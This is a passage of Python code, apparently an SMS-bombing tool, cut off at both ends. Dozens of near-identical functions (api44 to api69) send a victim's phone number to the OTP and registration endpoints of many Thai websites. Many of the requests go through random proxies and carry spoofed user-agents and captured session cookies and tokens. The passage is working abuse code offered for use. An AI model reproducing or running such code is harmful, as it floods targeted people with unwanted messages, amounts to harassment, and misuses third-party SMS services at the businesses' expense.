      "_fbp=fb.1.1664699330289.47112595; XSRF-TOKEN=eyJpdiI6Ijk3cVRMUndzZ2FUME8wV2VzRXFaWWc9PSIsInZhbHVlIjoiQjRkNzlNYXR2TWtSWmNySlFYVjBoQk80RGJMR215RXVFUjRuMTFNYm5ocGRDRmNGcHNjWmpOeUdnOWlPbmFhVXA5eG1LUlB2SVZEMjRFWEVITTRZV1hzZUtZenArenZjK0R3UE5OTUdTQkVWUG1tYmkrTG1NWWFiTUZOZ1NRMlIiLCJtYWMiOiI3Y2M1OGJkMzg2MzZkZDYwNjlmNjNkMmFkYWZlZDVkNjliZGJjMjUwN2MyMjJmYzgxODE3ZGYxOWY1NWU4MzhlIiwidGFnIjoiIn0%3D; iship_session=eyJpdiI6IjdueEZQTU5Kc0FXZ0hjeVF0L2s2WVE9PSIsInZhbHVlIjoidHNzZ1RINDhta1BnUkFic29hdFlMNU8zVWt0MGZYbUVMb1Q0ZjM0OVR5cFlSbE01NlNuMWRoeGF4SldiVHN3U3JFZWg5dnJvMEZHbnF6cnlNdG45SmZjSGxqRkNRN0w0T3oyclBHc09ZM2svd3VZZkl4TG9NRHFLMTIxeGhvd2oiLCJtYWMiOiJhMTBjZThjNGU5M2Y0NjM1MTQ4ZTI4MGFmMzkxMmQ4ZmY0NjljNGM5YjBkZWZkMGIxYTM5Y2Y5MDgyNWZkOTk1IiwidGFnIjoiIn0%3D; _gcl_au=1.1.1744992984.1664699333; _ga_5H8RG35JM3=GS1.1.1664699330.1.1.1664699332.0.0.0; _gid=GA1.2.1851918371.1664699333; _gat_UA-208577766-1=1; _ga=GA1.1.1543229521.1664699330; _ga_9QF6J7SNMX=GS1.1.1664699332.1.0.1664699332.0.0.0"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api44(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.get(
    f"https://4k6hzpuupa.execute-api.ap-southeast-1.amazonaws.com/dev/request-otp/+66{phone[1:]}",
    headers={
      "authority":
      "4k6hzpuupa.execute-api.ap-southeast-1.amazonaws.com",
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api45(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://www.ctrueshop.com/member.php?page=25&type=9",
    headers={
      "accept":
      "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
      "content-type":
      "application/x-www-form-urlencoded",
      "cookie":
      "PHPSESSID=1po9v1nrrem5fr8co6urk37lv1; _gcl_au=1.1.867007754.1665302231; _ga=GA1.2.1978432786.1665302231; _gid=GA1.2.1842911343.1665302231; _gat_gtag_UA_19183081_1=1; __sdwc=0978bae8-1717-4f1b-9f1a-dcf9dce81fa8; rchatbox:checkCrossOriginWebdata=1665302236917",
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36"
    },
    data=f"tel1={phone}&affiliate=2&social=",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api46(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = get(
    f"https://bkk-api.ks-it.co/Vcode/register?country_code=66&phone={phone}&sms_type=1&user_type=2&app_version=4.3.25&device_id=79722530562d973f&app_device_param=%7B%22os%22%3A%22Android%22%2C%22app_version%22%3A%224.3.25%22%2C%22model%22%3A%22A37f%22%2C%22os_ver%22%3A%225.1.1%22%2C%22ble%22%3A%220%22%7D&language=th&token=",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api47(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://api.giztix.com/graphql",
    headers={
      "user-agent":
      "Mozilla/5.0 (Linux; Android 6.0.1; SM-J700F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36"
    },
    json={
      "operationName":
      "OtpGeneratePhone",
      "variables": {
        "phone": f"66{phone[1:]}"
      },
      "query":
      "mutation OtpGeneratePhone($phone: ID!) {\n  otpGeneratePhone(phone: $phone) {\n    ref\n    __typename\n  }\n}\n"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api48(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://trainflix-api.xeersoft.co.th/api/otpphone/register",
    headers={
      "User-Agent":
      "Mozilla/5.0 (Linux; Android 6.0.1; SM-J700F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
      "Accept": "application/json, text/plain, */*",
      "Content-Type": "application/json"
    },
    json={"numberphone": phone},
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api49(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://dso.panggame.com/1/verify/send",
    headers={
      "content-type":
      "application/json;charset=UTF-8",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 6.0.1; SM-J700F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
      "cookie":
      "_ga=GA1.1.1204499527.1666053101;_gcl_au=1.1.1227846426.1666053101;_fbp=fb.1.1666053101625.1278839242;_ga_2THGVDHQ7D=GS1.1.1666053101.1.1.1666053106.55.0.0;buttMsg=1666053125212"
    },
    json={
      "verify_source": 1,
      "verify_type": 1,
      "phone": f"{phone[1:]}",
      "areacode": "66"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api50(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://admin-api.24fix.tech/auth/otp/request",
    headers={
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36"
    },
    json={"phoneNumber": phone},
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api51(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = post(
    "https://www.vegas77slots.com/auth/send_otp",
    data=
    f"phone={phone}&otp=&password=&bank=&bank_number=&full_name=&ref=21076",
    headers={
      "content-type": "application/x-www-form-urlencoded",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
      "cookie": "vegas77slots=pj5kj4ovnk2fao1sbaid2eb76l1iak7b"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api52(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://kaspy.com/sms_63Vswc5dWk/sms.php/",
    headers={
      "Content-Type":
      "application/x-www-form-urlencoded; charset=UTF-8",
      "X-Requested-With":
      "XMLHttpRequest",
      "User-Agent":
      "Mozilla/5.0 (Linux; Android 6.0.1; SM-J700F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
      "Cookie":
      "PHPSESSID=mvqfmd1daih60ep28gj9nrn04s; __atssc=google%3B1; __atuvc=2%7C42; __atuvs=634df68d89321b08001; private_content_version=93eb667db1caa66571dcb26591913a1e; mage-cache-storage=%7B%7D; mage-cache-storage-section-invalidation=%7B%7D; mage-cache-sessid=true; form_key=fSk22U7uobzfYUUe; section_data_ids=%7B%22cart%22%3A1666053825%2C%22messages%22%3A1666053825%2C%22customer%22%3A1666053825%2C%22compare-products%22%3A1666053825%2C%22last-ordered-items%22%3A1666053825%2C%22directory-data%22%3A1666053825%2C%22captcha%22%3A1666053825%2C%22instant-purchase%22%3A1666053825%2C%22persistent%22%3A1666053825%2C%22review%22%3A1666053825%2C%22wishlist%22%3A1666053825%2C%22chatData%22%3A1666053816%2C%22recently_viewed_product%22%3A1666053825%2C%22recently_compared_product%22%3A1666053825%2C%22product_data_storage%22%3A1666053825%2C%22paypal-billing-agreement%22%3A1666053825%7D; _ga=GA1.2.1819946247.1666053827; _gid=GA1.2.2014825757.1666053827; _gat=1; mage-messages="
    },
    data=f"phoneVerifyFromSites={phone}",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api53(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://davyjones.mrwed.cloud/customer/register/get-otp",
    headers={
      "accept":
      "application/json, text/plain, */*",
      "content-type":
      "application/json",
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36"
    },
    json={
      "countryCode": "TH",
      "phoneNumber": phone
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api54(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.put(
    f"https://www.xn--24-3qi4duc3a1a7o.net/api/common/otp/request/{phone}",
    headers={
      "content-type":
      "application/json;charset=UTF-8",
      "accept":
      "application/json, text/plain, */*",
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36"
    },
    json={"method": "register"},
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api55(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://m-api.hhh-st1.xyz/api/otp/register",
    headers={
      "content-type":
      "application/json",
      "accept":
      "application/json, text/plain, */*",
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36"
    },
    json={
      "applicant": phone,
      "serviceName": "hihuay.com"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api56(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://services.eventpass.co/eventpass-accounts/otp/send",
    headers={
      "user-agent":
      "Mozilla/5.0 (Linux; Android 6.0.1; SM-J700F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
      "content-type": "application/json"
    },
    json={
      "send_to": phone,
      "send_otp_type": "mobile",
      "otp_type": "register"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api57(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://www.sabuyebuy.com/wp-json/api/v3/send-otp",
    headers={
      "user-agent":
      "Mozilla/5.0 (Linux; Android 6.0.1; SM-J700F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
      "accept": "application/json, text/plain, */*",
      "content-type": "application/json"
    },
    json={
      "first_name": "Sodmms",
      "last_name": "Somxns",
      "address": "",
      "birthday": "",
      "phone": phone,
      "commissions_id": "",
      "email_address": "Sujsks929@krkds.sksks",
      "password": "as257400",
      "agreements": "true",
      "uuid": "c31fa698-c78c-4c33-8b78-bf1692df88c4",
      "affiliate_id": 0
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api58(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://api.best-inc.co.th/account/sendlogincode",
    headers={
      "content-type":
      "application/x-www-form-urlencoded",
      "authorization":
      "Bearer null",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 6.0.1; SM-J700F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36"
    },
    data=f"phoneNumber=%22{phone}%22")
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api59(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://www.beauticool.com/?m=request_otp",
    headers={
      "user-agent":
      "Mozilla/5.0 (Linux; Android 6.0.1; SM-J700F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
      "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
      "cookie":
      "PHPSESSID=rhq2hpsfsr3u3ji2pie67j99u0;_ga=GA1.1.1106451021.1666928426;trustedsite_visit=1;loadapp=true;_ga_PZZ327LRJ2=GS1.1.1666928426.1.1.1666928451.0.0.0",
      "x-requested-with": "XMLHttpRequest"
    },
    data=f"tel={phone}")
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api60(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.get(
    f"http://m.vcanbuy.com/gateway/msg/send_regist_sms_captcha_new?mobile=66-{phone[1:]}",
    headers={
      "User-Agent":
      "Mozilla/5.0 (Linux; Android 6.0.1; SM-J700F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
      "Cookie":
      "_gcl_au=1.1.1240019298.1666928991; _gid=GA1.2.1014703120.1666928992; _gat_gtag_UA_42073293_1=1; _gat_UA-42073293-1=1; _ga=GA1.1.1652017962.1666928992; _tt_enable_cookie=1; _ttp=c9379e8a-4412-4cb2-9995-4cc812b3490b; _fbp=fb.1.1666928993552.476869943; _ga_YDQTL3X3WX=GS1.1.1666928992.1.0.1666928998.0.0.0"
    })
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api61(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://api.watsons.co.th/api/v2/wtcth/forms/combinedRegistrationForm/steps/wtcth_combinedRegistrationForm_step1/validateAndPrepareNextStep?fields=ASIA_DEFAULT&lang=th&curr=THB",
    headers={
      "user-agent": generate_user_agent(),
      "authorization": "bearer KDT4GwC7WLHdgLurm3ChB_vvvBE"
    },
    json={
      "otpTokenRequest": {
        "action": "REGISTRATION",
        "type": "SMS",
        "countryCode": "66",
        "target": phone
      },
      "defaultAddress": {
        "mobileNumberCountryCode": "66",
        "mobileNumber": phone
      },
      "mobileNumber": phone
    })
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api62(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.get(
    f"https://users.cars24.co.th/oauth/consumer-app/otp/{phone[1:]}?gaClientId=2050278932.1666930228&user-type=buyer&lang=th",
    headers={
      "user-agent":
      "Mozilla/5.0 (Linux; Android 6.0.1; SM-J700F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
      "cookie":
      "_gcl_au=1.1.786653043.1666930228;_gid=GA1.3.2033124357.1666930228;_dc_gtm_UA-65843992-28=1;_ga=GA1.3.2050278932.1666930228;_gaexp=GAX1.3.wdMsU-TcQXeB5H9GO-G4Tw.19357.1!AoYo68DrQk-jlcseD-b4FQ.19330.2!mDL1fU8cRPmYzvHq-QSfqg.19330.2;_fbp=fb.2.1666930233269.696060227;_hjSessionUser_2738441=eyJpZCI6IjA3ODJhN2RlLTEyNGItNWFjNy05MmE3LTcwNWE0YTllNTJiMSIsImNyZWF0ZWQiOjE2NjY5MzAyMzI3NzIsImV4aXN0aW5nIjpmYWxzZX0=;_hjFirstSeen=1;_hjSession_2738441=eyJpZCI6ImY1MzllZDk0LWJlMjQtNDM0ZS05OGY1LWI0ODZhM2MzYTBkMiIsImNyZWF0ZWQiOjE2NjY5MzAyMzMzNTMsImluU2FtcGxlIjp0cnVlfQ==;_hjAbsoluteSessionInProgress=1;cto_bundle=YVwhbF9hWWRuREsxRm5VZnFpWGVpM0FxdGNTZ201Y2s5REUyT2pxVVVqNGZiS2pQaG5meXN2SXVLMzBCJTJGS3BuNWV4WGklMkY0ZjQxT2tRQnQ1ZkRzU0NibTd3MGxNTFViSDRRR1BrU21vdm5YcyUyRm1Da0xWaXRXayUyRlpBYmV5MUlBMjNaUVJYMmVncnJOajUwa0t6ZndWJTJCcmMzYzBRJTNEJTNE;_ga_7VGYE5TTVG=GS1.1.1666930228.1.1.1666930253.35.0.0"
    })
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api63(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://api.monkeyeveryday.com/graphql",
    headers={
      "User-Agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Safari/537.36",
      "content-type": "application/json"
    },
    json={
      "operationName":
      "requestRegistrationOtp",
      "variables": {
        "phone": phone
      },
      "query":
      "mutation requestRegistrationOtp($phone: String!) {\n  requestRegistrationOtp(phone: $phone) {\n    token\n    __typename\n  }\n}\n"
    })
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api64(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://www.siamtv.com/api/magento/stvRequestOtp",
    headers={
      "cookie":
      "vsf-currency=THB; vsf-country=TH; _ga=GA1.3.1312430802.1667567753; _gid=GA1.3.178051979.1667567754; _gac_UA-183730445-1=1.1667567754.EAIaIQobChMIoaLX8s2U-wIVp51LBR3W_gpXEAAYAyAAEgIIsvD_BwE; _gat_UA-183730445-1=1; _ga=GA1.2.1312430802.1667567753; _gid=GA1.2.178051979.1667567754; _gac_UA-183730445-1=1.1667567754.EAIaIQobChMIoaLX8s2U-wIVp51LBR3W_gpXEAAYAyAAEgIIsvD_BwE; __lt__cid=d5a27710-ec28-4022-91ca-dda0053f169f; __lt__sid=7ca12acd-84bf7c1b; _fbp=fb.1.1667567755240.1303713922; __cf_bm=07yQ6q1Uqv4dBbIkcp0TgU_Ya.XIO0.5GltXMdNCGuE-1667567756-0-AcHVGl4CSvOQI7KQu+tnHThJtDxHE14G52Vt5xyptZUPZ3sUAlsVxrXehUZz9Hjl1c77sZBkfJeHCS+nd9YyuMEDPvNFuOOghbnB1D5Bk5u0y0Fplnlqcu9EWa32qJO7dA==; _fw_crm_v=2c4d0f87-2a84-4600-ab72-fa60cd7cae83; _tt_enable_cookie=1; _ttp=50187aa7-d037-40a7-a98f-07f6c5731f57; _ga_170K2683YN=GS1.1.1667567753.1.1.1667567759.54.0.0",
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Safari/537.36",
      "content-type": "application/json;charset=UTF-8"
    },
    json=[{
      "action": "register",
      "provider": "mobile",
      "recipient": phone
    }])
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api65(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://service-api.auto1.co.th/w/user/request-otp-on-register",
    headers={
      "content-type":
      "application/json;charset=UTF-8",
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Safari/537.36"
    },
    json={
      "ConsentFlag": "true",
      "AcceptPolicy": "true",
      "Tel": phone,
      "OTPId": "",
      "OTP1": "",
      "OTP2": "",
      "OTP3": "",
      "OTP4": "",
      "OTP5": "",
      "OTP6": "",
      "Email": "",
      "Pin1": "",
      "Pin2": "",
      "Pin3": "",
      "Pin4": "",
      "Pin5": "",
      "Pin6": "",
      "PinConfirm1": "",
      "PinConfirm2": "",
      "PinConfirm3": "",
      "PinConfirm4": "",
      "PinConfirm5": "",
      "PinConfirm6": "",
      "FirstName": "",
      "LastName": ""
    })
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api66(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://api.yellowtire.com/api/user/request-otp",
    headers={
      "Content-Type":
      "application/json",
      "User-Agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Safari/537.36"
    },
    json={"tel": phone})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api67(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://api.swopmart.co.th/graphql",
    headers={
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Safari/537.36",
      "authorization": "Bearer undefined"
    },
    json={
      "operationName":
      "requestOtpPhoneNumber",
      "variables": {
        "phoneNumber": phone
      },
      "query":
      "mutation requestOtpPhoneNumber($phoneNumber: String!) {\n  requestOtpPhoneNumber(phoneNumber: $phoneNumber)\n}"
    })
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api68(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://graph.firster.com/graphql",
    headers={
      "user-agent":
      "Mozilla/5.0 (Linux; Android 6.0.1; SM-J700F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
      "content-type": "application/json"
    },
    json={
      "operationName":
      "sendOtp",
      "variables": {
        "input": {
          "mobileNumber": f"{phone[1:]}",
          "phoneCode": "THA-66"
        }
      },
      "query":
      "mutation sendOtp($input: SendOTPInput!) {\n  sendOTPRegister(input: $input) {\n    token\n    otpReference\n    expirationOn\n    __typename\n  }\n}\n"
    })
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api69(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://openapi.bigc.co.th/customer/v1/otp",
    headers={
      "user-agent":
      "Mozilla/5.0 (Linux; Android 6.0.1; SM-J700F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36",
      "content-type": "application/json"
    },
    json={"phone_no": phone})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api70(phone):
